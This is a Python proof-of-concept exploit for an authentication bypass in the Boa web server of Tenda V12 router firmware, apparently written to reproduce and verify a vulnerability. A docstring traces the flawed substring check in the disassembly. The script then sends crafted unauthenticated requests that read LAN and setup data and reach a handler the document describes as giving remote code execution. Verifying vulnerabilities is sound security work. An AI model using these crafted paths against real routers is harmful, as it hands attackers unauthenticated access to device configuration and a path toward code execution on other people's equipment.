#!/usr/bin/env python3
"""VULN-v12-misc2-substrbypass - Tenda V12 V56.1.1.11 Boa auth_authorize "/common"|"/lang" substring exemption.

Root cause (vendor /bin/boa, unmodified, MIPS32 BE, auth_authorize 0x42122c):
  When the source IP has no login entry, auth_authorize checks two strstr()
  exemptions before the 9-resource exact login whitelist and the login redirect:

      00421468  a0 = path ; a1 = "/common" (0x4d2aac) ; call strstr
      00421494  bnez $v0, 0x4214d0          -> authorized
      0042149c  a0 = path ; a1 = "/lang"   (0x4d2ab4) ; call strstr
      004214c8  beqz $v0, 0x4214dc          -> not exempt
      004214d0  addiu $t8, $zero, 1 ; b 0x421888 -> return 1 (AUTHORIZED)
      004214dc  ... next: lockout page, then the 9 login resources, else 302

  The intent was to let the login page load /common/... and /lang/... static
  assets without a session.  The implementation is a substring test on the whole
  request path, so any path that merely CONTAINS "/common" or "/lang" skips the
  auth gate completely (return 1 = continue).

  To reach a boaFormDefine handler the request also has to be dispatched as a
  script and carry the "/boaform/admin/" marker that handleForm (0x42343c)
  searches for to derive the handler name.  Because "/boaform/" is a ScriptAlias
  to /web in boa.conf, both requirements are met by putting any text after
  "/boaform/" and then the literal "/boaform/admin/" plus the handler name:

      GET /boaform/common/boaform/admin/formGetInfo HTTP/1.0
        -> translate_uri: alias "/boaform/" matches -> script dispatch
        -> auth_authorize: no session, but strstr(path, "/common") != NULL
           -> return 1 (AUTHORIZED)
        -> handleForm: strstr(path, "/boaform/admin/") -> name "formGetInfo"
           -> registered handler runs and answers JSON, unauthenticated

  Same for the "/lang" substring: /boaform/langX/boaform/admin/formGetInfo

  This is a different root cause from VULN-v12-misc-authbypass (the prefix
  boundary bug in the memcmp/boundary test at 0x4212f4..0x42134c): here the
  memcmp/prefix logic is never reached; the strstr exemption short-circuits.

What this PoC checks (every request carries X-Repro-Nonce):
  1. control: unauth GET /boaform/formGetInfo                     -> 302 login
  2. control: unauth GET /boaform/Xcommon/boaform/admin/formGetInfo
              (same handler name, no "/common" substring)         -> 302 login
  3. control: unauth GET /easySet.html                            -> 302 login
  4. trigger: unauth GET /boaform/common/boaform/admin/formGetInfo
              -> HTTP 200 + JSON "lanIp"/"lanMask" (handler output)
  5. trigger: unauth GET /boaform/langX/boaform/admin/formGetInfo
              -> HTTP 200 + JSON (the "/lang" substring arm)
  6. trigger: unauth GET /boaform/common/boaform/admin/easySetupInfo
              -> HTTP 200 + JSON "onlineLink"/"wanMode"
  7. trigger: unauth POST /boaform/common/boaform/admin/formImportOMCIShell
              (empty body) -> handler's own error page (not 302): the
              CVE-2026-155218 RCE handler is reachable without authentication
  8. control: /easySet.html is still 302 at the end (we never logged in)

Usage:
    python3 poc/vuln-v12-misc2-substrbypass.py --target http://127.0.0.1:56936
    REPRO_NONCE=RV-... python3 poc/vuln-v12-misc2-substrbypass.py --target 127.0.0.1 --port 56936
"""
import argparse
import json
import os
import secrets
import socket
import sys
import traceback

COMMON = "/boaform/common/boaform/admin/"
LANG = "/boaform/langX/boaform/admin/"
LOGIN_LOC = "/admin/login.asp"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


_TOKEN = None


def token():
    global _TOKEN
    if _TOKEN is None:
        _TOKEN = nonce() or ("LOCAL-" + secrets.token_hex(8))
    return _TOKEN


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return Resp(data)


def get(host, port, path):
    return http_raw(host, port, "GET", path)


def post(host, port, path, body=b""):
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body)


def is_login_redirect(r):
    return r.status == 302 and LOGIN_LOC in r.location


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d nonce=%s" % (host, port, nonce() or "<none>"))

    tok = token()
    print("token=%s" % tok)
    checks = Checks()

    # 1. control: plain handler URL without a session -> login redirect
    r = get(host, port, "/boaform/formGetInfo")
    checks.add("control: unauth GET /boaform/formGetInfo -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    # 2. control: same handler name in the same position, but WITHOUT the
    #    "/common" or "/lang" substring in the path -> still refused
    r = get(host, port, "/boaform/Xcommon/boaform/admin/formGetInfo")
    checks.add("control: unauth GET /boaform/Xcommon/boaform/admin/formGetInfo "
               "(no /common substring) -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    # 3. control: any protected page is still refused (no session yet)
    r = get(host, port, "/easySet.html")
    checks.add("control: unauth GET /easySet.html -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    # 4. trigger: "/common" substring exemption + handler dispatch
    r = get(host, port, COMMON + "formGetInfo")
    ok4 = (r.status == 200 and b'"lanIp"' in r.body and b'"lanMask"' in r.body)
    checks.add("trigger: unauth GET " + COMMON + "formGetInfo -> 200 JSON",
               ok4,
               "status=%s body=%r" % (r.status, r.text(200)))

    # 5. trigger: "/lang" substring arm
    r = get(host, port, LANG + "formGetInfo")
    ok5 = (r.status == 200 and b'"lanIp"' in r.body and b'"lanMask"' in r.body)
    checks.add("trigger: unauth GET " + LANG + "formGetInfo -> 200 JSON",
               ok5,
               "status=%s body=%r" % (r.status, r.text(200)))

    # 6. trigger: a second handler, different JSON payload
    r = get(host, port, COMMON + "easySetupInfo")
    ok6 = (r.status == 200 and b'"onlineLink"' in r.body and b'"wanMode"' in r.body)
    checks.add("trigger: unauth GET " + COMMON + "easySetupInfo -> 200 JSON",
               ok6,
               "status=%s body=%r" % (r.status, r.text(200)))

    # 7. trigger: the CVE-2026-155218 RCE handler is reachable too
    r = post(host, port, COMMON + "formImportOMCIShell", b"")
    ok7 = (r.status != 302 and b"<h4>" in r.body)
    checks.add("trigger: unauth POST " + COMMON + "formImportOMCIShell -> "
               "handler error page (not 302)",
               ok7,
               "status=%s body[:160]=%r" % (r.status, r.text(160)))

    # 8. control: still unauthenticated after all triggers
    r = get(host, port, "/easySet.html")
    checks.add("control: /easySet.html still 302 login after triggers (never logged in)",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    ok = checks.all_ok
    if args.json:
        print(json.dumps({"checks": checks.items, "token": tok}, ensure_ascii=False, indent=2))
    evidence = (
        "unauth GET /boaform/formGetInfo -> 302 login; unauth GET "
        "/boaform/Xcommon/boaform/admin/formGetInfo -> 302 login; unauth GET "
        "/boaform/common/boaform/admin/formGetInfo -> 200 JSON lanIp/lanMask; "
        "unauth GET /boaform/langX/boaform/admin/formGetInfo -> 200 JSON; "
        "unauth GET /boaform/common/boaform/admin/easySetupInfo -> 200 JSON; "
        "unauth POST /boaform/common/boaform/admin/formImportOMCIShell -> "
        "handler error page (not 302); /easySet.html stays 302 (no login) "
        "token=%s" % tok
    )
    finish("PASS" if ok else "FAIL", evidence)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
